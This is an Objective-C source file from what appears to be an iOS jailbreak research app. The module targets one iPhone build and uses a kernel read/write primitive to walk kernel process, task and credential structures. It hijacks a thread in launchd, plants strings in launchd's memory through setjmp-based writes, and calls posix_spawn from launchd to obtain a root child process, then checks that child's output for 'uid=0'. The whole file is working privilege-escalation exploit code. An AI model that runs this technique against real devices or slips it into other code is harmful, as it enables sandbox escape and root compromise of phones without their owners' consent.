// Sources/Modules/KPJailbreakSpawnModule.m
#import "KPJailbreakSpawnModule.h"
#import "KPRootRemoteCallModule.h"
#import "KPSoftSymbols.h"
#import "KPStage3KernelHelpers.h"
#import "KPLog.h"
#import "krw.h"

#import <dlfcn.h>
#import <fcntl.h>
#import <mach/mach.h>
#import <stddef.h>
#import <stdint.h>
#import <string.h>
#import <unistd.h>

static const uint32_t kKJProcTaskOff = 0x768;
static const uint32_t kKJTROTaskOff = 0x28;
static const size_t kKJSpillStride = 0x50; // 80 bytes = x19..x28

typedef struct {
    const char *path;
    uint32_t mode;          // 1 = X_OK, 0 = F_OK
    BOOL canSpawn;          // safe quick-exit CLI invocation allowed
    const char *arg1Key;    // "version" -> use versionOff, else NULL
    uint32_t off;
    int32_t accRet;
} KJPathItem;

@interface KPJailbreakSpawnModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@property (nonatomic, assign) BOOL excludedFromRunAll;
@property (nonatomic, assign, readwrite) BOOL lastRunPassed;
@property (nonatomic, copy, readwrite) NSString *statusSummary;
@end

@implementation KPJailbreakSpawnModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"stage3.jailbreak.root_spawn_probe";
        _title = @"Root Spawn & Sileo Probe";
        _subtitle = @"posix_spawn child from launchd uid=0 + bootstrap/Sileo prerequisites audit";
        _icon = @"hammer.fill";
        _section = KPTestSectionRoot;
        _excludedFromRunAll = YES;
        _lastRunPassed = NO;
        _statusSummary = @"Not run";
    }
    return self;
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString string];
    [report appendString:@"=== KexProofV6 · Root Spawn & Sileo Feasibility Probe ===\n"];

    NSString *machine = KPS3SysctlString("hw.machine");
    NSString *build = KPS3SysctlString("kern.osversion");
    [report appendFormat:@"Device: %@ / %@ | pid=%d uid=%d euid=%d\n",
     machine, build, getpid(), getuid(), geteuid()];

    self.lastRunPassed = NO;
    self.statusSummary = @"Failed";

    if (![machine isEqualToString:@"iPhone16,1"] || ![build isEqualToString:@"24A446"]) {
        self.statusSummary = @"Target mismatch (not 24A446)";
        [report appendString:@"VERDICT: TARGET_MISMATCH\n"];
        return report;
    }
    if (!krw_is_ready()) {
        self.statusSummary = @"KRW not ready";
        [report appendString:@"BLOCKED: KRW is not initialized. Tap 'KRW (Terminus)' first.\nVERDICT: KRW_NOT_READY\n"];
        return report;
    }

    KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;
    BOOL bulkActive = KPS3BeginBulkSession(report);
    if (!bulkActive) {
        self.statusSummary = @"Bulk session unavailable";
        [report appendString:@"VERDICT: BULK_SESSION_UNAVAILABLE\n"];
        return report;
    }

    NSString *verdict = @"SPAWN_PROBE_ABORT";
    NSString *summary = @"Aborted";

    @try {
        uint64_t roStart = 0, roEnd = 0;
        KPRead64(KP24A446ROZoneBoundsUnslid + slide, &roStart);
        KPRead64(KP24A446ROZoneBoundsUnslid + 8 + slide, &roEnd);
        KPRSetROZoneBounds(roStart, roEnd);
        if (!roStart || roEnd <= roStart) {
            verdict = @"ROZONE_BOUNDS_FAIL";
            summary = @"RO-zone bounds read failed";
        } else {
            uint64_t selfProc = KPFindSelfProc24A446(slide, report);
            uint64_t selfTask = selfProc ? (selfProc + kKJProcTaskOff) : 0;
            uint64_t procRO = selfProc ? KPRReadKObjPtr(selfProc + KP24A446ProcROOffset) : 0;
            uint64_t prTask = procRO ? KPRReadKObjPtr(procRO + KP24A446ProcROTaskOffset) : 0;
            uint64_t taskPortKobj = selfTask ? KPRThreadByPort(selfTask, mach_task_self()) : 0;
            mach_port_t selfMach = mach_thread_self();
            uint64_t selfThreadKobj = selfTask ? KPRThreadByPort(selfTask, selfMach) : 0;
            KPRDeallocPort(selfMach);
            uint64_t selfTro = selfThreadKobj ? KPRTroForThread(selfThreadKobj) : 0;
            uint64_t selfTroTask = selfTro ? KPRReadKObjPtr(selfTro + kKJTROTaskOff) : 0;
            BOOL layoutOK = (selfProc != 0 && selfTask != 0 && prTask == selfTask &&
                             taskPortKobj == selfTask && selfTro != 0 &&
                             selfTroTask == selfTask);
            [report appendFormat:@"preflight: layoutOK=%d selfTask=0x%llx\n",
             layoutOK, (unsigned long long)selfTask];

            if (!layoutOK) {
                verdict = @"PREFLIGHT_LAYOUT_FAIL";
                summary = @"Preflight layout mismatch (0 writes)";
            } else {
                uint64_t localScrSlide = KPRLocalSharedCacheSlide();
                uint32_t taskSharedOff = 0;
                if (localScrSlide && localScrSlide < 0x100000000ULL) {
                    uint8_t blob[0x200];
                    if (KPRReadBuf(selfTask + 0x500, blob, sizeof(blob))) {
                        for (size_t o = 0; o + 4 <= sizeof(blob); o += 4) {
                            uint32_t v = 0;
                            memcpy(&v, blob + o, 4);
                            if (v == (uint32_t)localScrSlide) {
                                taskSharedOff = (uint32_t)(0x500 + o);
                                break;
                            }
                        }
                    }
                }

                uint64_t launchdProc = KPS3FindProcByPid24A446(1, slide, report);
                uint64_t launchdTask = launchdProc ? (launchdProc + kKJProcTaskOff) : 0;
                uint64_t lProcRO = launchdProc ? KPRReadKObjPtr(launchdProc + KP24A446ProcROOffset) : 0;
                uint64_t lPrTask = lProcRO ? KPRReadKObjPtr(lProcRO + KP24A446ProcROTaskOffset) : 0;
                uint32_t lPid = 0, lCredUid = UINT32_MAX;
                if (launchdProc) {
                    KPRead32(launchdProc + KP24A446ProcPidOffset, &lPid);
                }
                uint64_t lUcred = lProcRO ? KPRReadKObjPtr(lProcRO + KP24A446ProcROUcredOffset) : 0;
                if (lUcred) KPRead32(lUcred + KP24A446UcredPosixOffset, &lCredUid);

                [report appendFormat:@"launchd: proc=0x%llx task=0x%llx pid=%u ucredUid=%u\n",
                 (unsigned long long)launchdProc, (unsigned long long)launchdTask,
                 lPid, lCredUid];

                if (!launchdProc || lPid != 1 || lPrTask != launchdTask || lCredUid != 0) {
                    verdict = @"LAUNCHD_PROC_VALIDATION_FAIL";
                    summary = @"launchd validation failed";
                } else {
                    int64_t fnAdjust = 0;
                    if (taskSharedOff && localScrSlide) {
                        uint32_t tScr = 0;
                        if (KPRRead32(launchdTask + taskSharedOff, &tScr) && tScr != 0) {
                            if (tScr != (uint32_t)localScrSlide && tScr < 0x10000000U) {
                                fnAdjust = (int64_t)tScr - (int64_t)(uint32_t)localScrSlide;
                            }
                        }
                    }

                    KPRSession ls;
                    NSString *ldVerdict = nil;
                    NSString *ldSummary = nil;
                    if (!KPRLaunchdSessionStart(&ls, launchdTask, slide, selfTask,
                                                report, "spawn-ld", &ldVerdict, &ldSummary)) {
                        verdict = ldVerdict ?: @"LAUNCHD_SESSION_START_FAIL";
                        summary = ldSummary ?: @"launchd session start failed";
                    } else {
                        BOOL ldRestored = NO;
                        @try {
                            uint64_t mallocFn = KPRTargetFn(KPRFnAddr("malloc"), fnAdjust);
                            uint64_t memsetFn = KPRTargetFn(KPRFnAddr("memset"), fnAdjust);
                            uint64_t setjmpFn = KPRTargetFn(KPRFnAddr("setjmp"), fnAdjust);
                            if (!setjmpFn) setjmpFn = KPRTargetFn(KPRFnAddr("_setjmp"), fnAdjust);
                            uint64_t accessFn = KPRTargetFn(KPRFnAddr("access"), fnAdjust);
                            uint64_t openFn = KPRTargetFn(KPRFnAddr("open"), fnAdjust);
                            uint64_t readFn = KPRTargetFn(KPRFnAddr("read"), fnAdjust);
                            uint64_t closeFn = KPRTargetFn(KPRFnAddr("close"), fnAdjust);
                            uint64_t usleepFn = KPRTargetFn(KPRFnAddr("usleep"), fnAdjust);
                            uint64_t strstrFn = KPRTargetFn(KPRFnAddr("strstr"), fnAdjust);
                            uint64_t spawnFn = KPRTargetFn(KPRFnAddr("posix_spawn"), fnAdjust);
                            uint64_t faInitFn = KPRTargetFn(KPRFnAddr("posix_spawn_file_actions_init"), fnAdjust);
                            uint64_t faDup2Fn = KPRTargetFn(KPRFnAddr("posix_spawn_file_actions_adddup2"), fnAdjust);
                            uint64_t faDestFn = KPRTargetFn(KPRFnAddr("posix_spawn_file_actions_destroy"), fnAdjust);

                            KJPathItem items[] = {
                                { "/usr/bin/id", 1, YES, NULL, 0, -999 },
                                { "/bin/id", 1, YES, NULL, 0, -999 },
                                { "/usr/bin/env", 1, YES, NULL, 0, -999 },
                                { "/usr/bin/uname", 1, YES, NULL, 0, -999 },
                                { "/usr/bin/true", 1, YES, NULL, 0, -999 },
                                { "/bin/true", 1, YES, NULL, 0, -999 },
                                { "/sbin/launchctl", 1, YES, "version", 0, -999 },
                                { "/bin/launchctl", 1, YES, "version", 0, -999 },
                                { "/usr/bin/launchctl", 1, YES, "version", 0, -999 },
                                { "/var/jb", 0, NO, NULL, 0, -999 },
                                { "/private/preboot", 0, NO, NULL, 0, -999 },
                                { "/bin/sh", 1, NO, NULL, 0, -999 },
                                { "/usr/bin/dpkg", 1, NO, NULL, 0, -999 },
                                { "/usr/bin/apt", 1, NO, NULL, 0, -999 },
                                { "/usr/libexec/xpcproxy", 1, NO, NULL, 0, -999 },
                            };
                            const int nItems = (int)(sizeof(items) / sizeof(items[0]));

                            NSString *helperPathObj = [NSBundle.mainBundle.bundlePath stringByAppendingPathComponent:@"kphelper"];
                            const char *helperCPath = helperPathObj.fileSystemRepresentation;
                            size_t helperCLen = strlen(helperCPath) + 1;
                            BOOL helperLocalExists = [NSFileManager.defaultManager fileExistsAtPath:helperPathObj];
                            [report appendFormat:@"bundle kphelper: path=%s localExists=%d strlen=%zu\n",
                             helperCPath, helperLocalExists, helperCLen];

                            uint8_t strBuf[640];
                            memset(strBuf, 0, sizeof(strBuf));
                            size_t spOff = 0;
                            BOOL strFit = YES;
                            for (int i = 0; i < nItems; i++) {
                                size_t sl = strlen(items[i].path) + 1;
                                if (spOff + sl > sizeof(strBuf)) { strFit = NO; break; }
                                items[i].off = (uint32_t)spOff;
                                memcpy(strBuf + spOff, items[i].path, sl);
                                spOff += sl;
                            }
                            size_t outPathOff = spOff, versionOff = 0, uid0Off = 0, rootStrOff = 0;
                            if (strFit && spOff + 48 + 16 + 16 + 16 <= sizeof(strBuf)) {
                                const char *outPath = "/private/var/root/kp6_spawn_child.txt";
                                size_t ol = strlen(outPath) + 1;
                                outPathOff = spOff;
                                memcpy(strBuf + spOff, outPath, ol); spOff += ol;

                                versionOff = (uint32_t)spOff;
                                memcpy(strBuf + spOff, "version", sizeof("version")); spOff += sizeof("version");

                                uid0Off = spOff;
                                memcpy(strBuf + spOff, "uid=0", sizeof("uid=0")); spOff += sizeof("uid=0");

                                rootStrOff = spOff;
                                memcpy(strBuf + spOff, "root", sizeof("root")); spOff += sizeof("root");
                            } else {
                                strFit = NO;
                            }

                            int nStrChunks = (int)((spOff + kKJSpillStride - 1) / kKJSpillStride);
                            if (nStrChunks > 8) strFit = NO;

                            BOOL helperStrFit = (helperCLen > 1 && helperCLen <= 160);
                            uint8_t helperBuf[160];
                            memset(helperBuf, 0, sizeof(helperBuf));
                            if (helperStrFit) {
                                memcpy(helperBuf, helperCPath, helperCLen);
                            }

                            uint64_t lbuf = 0;
                            uint64_t ma[1] = { 0x8000 };
                            BOOL lmallocOK = KPRSessionCall(&ls, mallocFn, ma, 1,
                                NULL, 0, 6000, &lbuf, report, "sp.malloc") &&
                                KPRIsPlausibleUserPtr(lbuf);

                            BOOL planted = lmallocOK && strFit;
                            if (planted) {
                                uint64_t msArgs[3] = { lbuf, 0, 0x8000 };
                                uint64_t msRet = 0;
                                planted = KPRSessionCall(&ls, memsetFn, msArgs, 3,
                                    NULL, 0, 6000, &msRet, report, "sp.memset_buf") && msRet == lbuf;
                            }
                            for (int i = 0; i < nStrChunks && planted; i++) {
                                uint64_t data[10];
                                uint64_t a1[1] = { lbuf + (uint64_t)i * kKJSpillStride };
                                memcpy(data, strBuf + (size_t)i * kKJSpillStride, sizeof(data));
                                uint64_t sret = 0;
                                planted = KPRSessionCall(&ls, setjmpFn, a1, 1,
                                    data, 10, 6000, &sret, report, "sp.setjmp_str");
                            }

                            uint64_t helperPathAddr = lbuf + 0x2000;
                            if (planted && helperStrFit && setjmpFn) {
                                for (int i = 0; i < 2 && planted; i++) {
                                    uint64_t hdata[10];
                                    uint64_t ha[1] = { helperPathAddr + (uint64_t)i * kKJSpillStride };
                                    memcpy(hdata, helperBuf + (size_t)i * kKJSpillStride, sizeof(hdata));
                                    uint64_t hsret = 0;
                                    planted = KPRSessionCall(&ls, setjmpFn, ha, 1,
                                        hdata, 10, 6000, &hsret, report, "sp.setjmp_helper_path");
                                }
                            }

                            if (!planted) {
                                verdict = @"STRING_TABLE_PLANT_FAIL";
                                summary = @"String table plant failed";
                                [report appendString:@"String table plant failed; skipping access/spawn steps.\n"];
                            } else {
                                [report appendString:@"\nACCESS TABLE (0 = OK, -1 = denied/missing):\n"];
                                BOOL accessLoopOK = YES;
                                for (int i = 0; i < nItems; i++) {
                                    uint64_t aa[2] = { lbuf + items[i].off, items[i].mode };
                                    uint64_t rr = 0;
                                    BOOL aok = KPRSessionCall(&ls, accessFn, aa, 2,
                                        NULL, 0, 5000, &rr, report, "sp.access");
                                    items[i].accRet = aok ? KPRRetInt32(rr) : -999;
                                    [report appendFormat:@"  [%s] mode=%u -> %d\n",
                                     items[i].path, items[i].mode, items[i].accRet];
                                    if (!aok) { accessLoopOK = NO; break; }
                                }

                                int32_t helperAccRet = -999;
                                if (accessLoopOK && helperStrFit) {
                                    uint64_t haa[2] = { helperPathAddr, 1 };
                                    uint64_t hrr = 0;
                                    BOOL haok = KPRSessionCall(&ls, accessFn, haa, 2,
                                        NULL, 0, 5000, &hrr, report, "sp.access_helper");
                                    helperAccRet = haok ? KPRRetInt32(hrr) : -999;
                                }
                                [report appendFormat:@"  [bundle kphelper] mode=1 -> %d\n", helperAccRet];

                                if (!accessLoopOK) {
                                    verdict = @"ACCESS_LOOP_ABORTED";
                                    summary = @"Access check aborted";
                                } else {
                                    BOOL useHelper = (helperAccRet == 0);
                                    int bestIdx = -1;
                                    if (!useHelper) {
                                        for (int i = 0; i < nItems; i++) {
                                            if (items[i].canSpawn && items[i].accRet == 0) {
                                                bestIdx = i;
                                                break;
                                            }
                                        }
                                    }
                                    [report appendFormat:@"Selected spawn candidate useHelper=%d index=%d\n",
                                     useHelper, bestIdx];

                                    if (!useHelper && bestIdx < 0) {
                                        verdict = @"NO_SPAWN_CANDIDATE_BINARY";
                                        summary = @"No known CLI binary with X_OK found; access table saved";
                                    } else {
                                        uint64_t lbufBase = lbuf;
                                        uint64_t pathAddr = useHelper ? helperPathAddr : (lbufBase + items[bestIdx].off);
                                        uint64_t arg1Addr = (!useHelper && items[bestIdx].arg1Key) ? (lbufBase + versionOff) : 0;
                                        uint64_t argvAddr = lbufBase + 0x520;
                                        uint64_t envpAddr = lbufBase + 0x700;
                                        uint64_t pidOutAddr = lbufBase + 0x500;
                                        uint64_t faAddr = lbufBase + 0x510;
                                        uint64_t outPathAddr = lbufBase + outPathOff;
                                        uint64_t readBufAddr = lbufBase + 0x800;

                                        uint64_t argvData[10];
                                        memset(argvData, 0, sizeof(argvData));
                                        argvData[0] = pathAddr;
                                        argvData[1] = arg1Addr;
                                        uint64_t avArgs[1] = { argvAddr };
                                        uint64_t avRet = 0;
                                        BOOL argvOK = setjmpFn &&
                                            KPRSessionCall(&ls, setjmpFn, avArgs, 1,
                                                argvData, 10, 6000, &avRet, report, "sp.setjmp_argv");

                                        int32_t outFd = -1, faInitRet = -1, dup1Ret = -1, dup2Ret = -1;
                                        int32_t spRet = -999, cInt = -999, faDestRet = -999;
                                        BOOL spawnCalled = NO;
                                        int64_t nread = -1;
                                        BOOL uid0Found = NO, rootFound = NO;

                                        if (argvOK && openFn && closeFn) {
                                            uint64_t oa[3] = { outPathAddr, (uint64_t)(O_WRONLY | O_CREAT | O_TRUNC), 0644 };
                                            uint64_t fdRaw = 0;
                                            if (KPRSessionCall(&ls, openFn, oa, 3, NULL, 0, 6000, &fdRaw, report, "sp.open_out")) {
                                                outFd = KPRRetInt32(fdRaw);
                                            }
                                            if (outFd >= 0 && faInitFn && faDup2Fn && faDestFn && spawnFn) {
                                                uint64_t ia[1] = { faAddr };
                                                uint64_t ir = 0;
                                                faInitRet = KPRSessionCall(&ls, faInitFn, ia, 1, NULL, 0, 6000, &ir, report, "sp.fa_init") ? KPRRetInt32(ir) : -1;

                                                uint64_t d1a[3] = { faAddr, (uint64_t)outFd, 1 };
                                                uint64_t d1r = 0;
                                                if (faInitRet == 0) {
                                                    dup1Ret = KPRSessionCall(&ls, faDup2Fn, d1a, 3, NULL, 0, 6000, &d1r, report, "sp.fa_dup2_1") ? KPRRetInt32(d1r) : -1;
                                                }
                                                uint64_t d2a[3] = { faAddr, (uint64_t)outFd, 2 };
                                                uint64_t d2r = 0;
                                                if (dup1Ret == 0) {
                                                    dup2Ret = KPRSessionCall(&ls, faDup2Fn, d2a, 3, NULL, 0, 6000, &d2r, report, "sp.fa_dup2_2") ? KPRRetInt32(d2r) : -1;
                                                }

                                                if (dup2Ret == 0) {
                                                    uint64_t spArgs[6] = { pidOutAddr, pathAddr, faAddr, 0, argvAddr, envpAddr };
                                                    uint64_t spRaw = 0;
                                                    spawnCalled = KPRSessionCall(&ls, spawnFn, spArgs, 6, NULL, 0, 8000, &spRaw, report, "sp.posix_spawn");
                                                    if (spawnCalled) spRet = KPRRetInt32(spRaw);
                                                }

                                                uint64_t faDa[1] = { faAddr };
                                                uint64_t faDr = 0;
                                                faDestRet = KPRSessionCall(&ls, faDestFn, faDa, 1, NULL, 0, 6000, &faDr, report, "sp.fa_destroy") ? KPRRetInt32(faDr) : -1;

                                                uint64_t ca[1] = { (uint64_t)outFd };
                                                uint64_t cr = 0;
                                                cInt = KPRSessionCall(&ls, closeFn, ca, 1, NULL, 0, 6000, &cr, report, "sp.close_out") ? KPRRetInt32(cr) : -999;
                                            } else if (outFd >= 0) {
                                                uint64_t ca[1] = { (uint64_t)outFd };
                                                uint64_t cr = 0;
                                                cInt = KPRSessionCall(&ls, closeFn, ca, 1, NULL, 0, 6000, &cr, report, "sp.close_out_no_fa") ? KPRRetInt32(cr) : -999;
                                            }

                                            if (spawnCalled && spRet == 0) {
                                                uint64_t ua[1] = { 250000 };
                                                uint64_t ur = 0;
                                                KPRSessionCall(&ls, usleepFn, ua, 1, NULL, 0, 6000, &ur, report, "sp.usleep250ms");

                                                uint64_t roa[3] = { outPathAddr, O_RDONLY, 0 };
                                                uint64_t rfdRaw = 0;
                                                if (KPRSessionCall(&ls, openFn, roa, 2, NULL, 0, 6000, &rfdRaw, report, "sp.open_read")) {
                                                    int32_t rfd = KPRRetInt32(rfdRaw);
                                                    if (rfd >= 0) {
                                                        uint64_t msa[3] = { readBufAddr, 0, 1024 };
                                                        uint64_t msr = 0;
                                                        KPRSessionCall(&ls, memsetFn, msa, 3, NULL, 0, 6000, &msr, report, "sp.memset_readbuf");

                                                        uint64_t ra[3] = { (uint64_t)rfd, readBufAddr, 900 };
                                                        uint64_t nrRaw = 0;
                                                        BOOL rdOK = KPRSessionCall(&ls, readFn, ra, 3, NULL, 0, 6000, &nrRaw, report, "sp.read_out");
                                                        nread = rdOK ? (int64_t)nrRaw : -1;

                                                        uint64_t rca[1] = { (uint64_t)rfd };
                                                        uint64_t rcr = 0;
                                                        KPRSessionCall(&ls, closeFn, rca, 1, NULL, 0, 6000, &rcr, report, "sp.close_in");

                                                        if (nread > 0 && strstrFn) {
                                                            uint64_t sa[2] = { readBufAddr, lbufBase + uid0Off };
                                                            uint64_t sr1 = 0;
                                                            if (KPRSessionCall(&ls, strstrFn, sa, 2, NULL, 0, 6000, &sr1, report, "sp.strstr_uid0")) {
                                                                uid0Found = (sr1 != 0);
                                                            }
                                                            uint64_t sa2[2] = { readBufAddr, lbufBase + rootStrOff };
                                                            uint64_t sr2 = 0;
                                                            if (KPRSessionCall(&ls, strstrFn, sa2, 2, NULL, 0, 6000, &sr2, report, "sp.strstr_root")) {
                                                                rootFound = (sr2 != 0);
                                                            }
                                                        }
                                                    }
                                                }
                                            }
                                        }

                                        ldRestored = KPRSessionStop(&ls, report, "spawn-ld");

                                        [report appendFormat:@"\nSPAWN SUMMARY:\n"
                                          "  outFd=%d close=%d\n"
                                          "  faInit=%d dup1=%d dup2=%d faDestroy=%d\n"
                                          "  posix_spawn called=%d ret=%d (0=OK)\n"
                                          "  child output nread=%lld bytes, contains 'uid=0'=%d, 'root'=%d\n"
                                          "  launchd thread restore clean=%d\n"
                                          "  app uid=%d (unchanged; child was spawned from launchd)\n",
                                         outFd, cInt, faInitRet, dup1Ret, dup2Ret, faDestRet,
                                         spawnCalled, spRet, (long long)nread, uid0Found, rootFound,
                                         ldRestored, getuid()];

                                        if (spawnCalled && spRet == 0 && uid0Found && ldRestored) {
                                            verdict = @"ROOT_SPAWN_UID0_PROVEN";
                                            summary = @"Root child proven: posix_spawn OK + uid=0 output";
                                        } else if (spawnCalled && spRet == 0) {
                                            verdict = @"ROOT_SPAWN_PROCESS_CREATED";
                                            summary = [NSString stringWithFormat:
                                                @"posix_spawn OK from launchd (nread=%lld uid0Str=%d rst=%d)",
                                                (long long)nread, uid0Found, ldRestored];
                                        } else {
                                            verdict = @"ROOT_SPAWN_POSIX_SPAWN_FAIL";
                                            summary = [NSString stringWithFormat:
                                                @"posix_spawn failed ret=%d (rst=%d)", spRet, ldRestored];
                                        }
                                    }
                                }
                            }
                        } @finally {
                            if (ls.active) {
                                ldRestored = KPRSessionStop(&ls, report, "spawn-ld");
                                if (!ldRestored && ![summary containsString:@"rst="]) {
                                    summary = [NSString stringWithFormat:@"%@ (rst=%d)", summary, ldRestored];
                                }
                            }
                        }
                    }
                }
            }
        }
    } @finally {
        KPS3EndBulkSession(bulkActive, report);
    }

    typedef int (*KJCsopsFn)(pid_t, unsigned int, void *, size_t);
    KJCsopsFn csopsFn = (KJCsopsFn)dlsym(RTLD_DEFAULT, "csops");
    uint32_t csflags = 0;
    int csOk = (csopsFn && csopsFn(getpid(), 0, &csflags, sizeof(csflags)) == 0);
    BOOL hasPlatform = (KPCopySelfEntitlementValue(@"platform-application") != nil);
    BOOL hasGetTaskAllow = (KPCopySelfEntitlementValue(@"get-task-allow") != nil);

    [report appendFormat:@"\nSILEO / BOOTSTRAP NOTES (local app side):\n"
      "  csops status=0x%08x (valid=%d get_task_allow=%d platform_binary=%d)\n"
      "  entitlements: platform-application=%@ get-task-allow=%@\n"
      "  Full Sileo requires: jailbreak bootstrap (/var/jb or /), dpkg/apt, sh/coreutils,\n"
      "  launch constraints / trust cache acceptance for spawned binaries, and sandbox profile.\n",
     csOk ? csflags : 0, (csflags & 1) != 0, (csflags & 4) != 0, (csflags & 0x04000000) != 0,
     hasPlatform ? @"YES" : @"NO", hasGetTaskAllow ? @"YES" : @"NO"];

    self.lastRunPassed = [verdict isEqualToString:@"ROOT_SPAWN_UID0_PROVEN"];
    self.statusSummary = summary ?: @"Done";
    [report appendFormat:@"\nVERDICT: %@\n", verdict];
    return report;
}

@end
